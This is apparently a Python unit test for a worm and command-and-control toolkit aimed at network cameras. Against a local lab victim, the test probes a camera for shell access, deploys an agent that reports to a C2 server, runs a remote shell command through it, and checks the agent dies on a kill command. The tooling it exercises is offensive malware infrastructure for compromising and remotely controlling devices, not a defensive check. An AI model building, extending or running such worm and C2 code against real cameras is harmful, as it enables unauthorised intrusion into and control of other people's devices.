import json
import os
import secrets
import tempfile
import threading
import time
import unittest
import urllib.request

import camcollect
import camservice
import camstore
from worm import c2, lab


class Deploy(unittest.TestCase):
    """svc -> deploy -> shell command -> kill, on a lab victim."""

    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.db = os.path.join(self.tmp, "cams.db")
        self.old_db = camstore.DB
        camstore.DB = self.db
        self.box = lab.Lab(1, 2460, self.tmp + "/v").start()
        self.port, self.user, self.password = self.box.passwords()[0]
        self.site = f"127.0.0.1:{self.port}"
        self.secret = secrets.token_bytes(16)
        self.state, self.srv = c2.serve(self.secret, 0)
        threading.Thread(target=self.srv.serve_forever, args=(0.1,), daemon=True).start()
        self.con = camstore.connect(self.db)
        camstore.upsert(self.con, {"id": "127-0-0-1-1", "host": "127.0.0.1",
                                   "port": self.port, "url": "http://127.0.0.1/x.jpg",
                                   "kind": "jpeg", "label": "lab"})
        camstore.mark(self.con, "127-0-0-1-1", "open", "", 0)

    def tearDown(self):
        subprocess_kill(self.site)
        self.srv.shutdown()
        self.srv.server_close()
        self.box.close()
        camstore.DB = self.old_db

    def test_deploy_runs_commands(self):
        cam = camstore.get(self.con, "127-0-0-1-1")
        res = camservice.probe(cam, [self.port], tries=3)
        self.assertEqual(res["shell"], 1, res)
        camstore.set_svc(self.con, cam["id"], res["svc"], res["banner"],
                         res["shell"], res["caps"])

        c2url = f"http://127.0.0.1:{self.srv.server_address[1]}"
        camcollect.deploy("", c2url, 5)
        self.assertEqual(camstore.get(self.con, "127-0-0-1-1")["stage"], "native")

        self.state.command(self.site, "shell", "id -un; echo 777")
        deadline = time.time() + 30
        value = ""
        while time.time() < deadline and "777" not in value:
            time.sleep(1)
            rows = [h for h in self.state.snapshot()["hosts"] if h["site"] == self.site]
            if rows and rows[0]["results"]:
                value = rows[0]["results"][-1]["r"]
        self.assertIn("777", value, value)

        self.state.command(self.site, "kill", "")
        deadline = time.time() + 20
        while time.time() < deadline and ps_running(self.site):
            time.sleep(1)
        self.assertFalse(ps_running(self.site), "agent survived kill")


def ps_running(marker):
    import subprocess
    out = subprocess.run(["ps", "auxww"], capture_output=True, text=True).stdout
    return marker in out and "--site " + marker in out


def subprocess_kill(marker):
    import subprocess
    subprocess.run(["pkill", "-f", "site " + marker], capture_output=True)


if __name__ == "__main__":
    unittest.main()
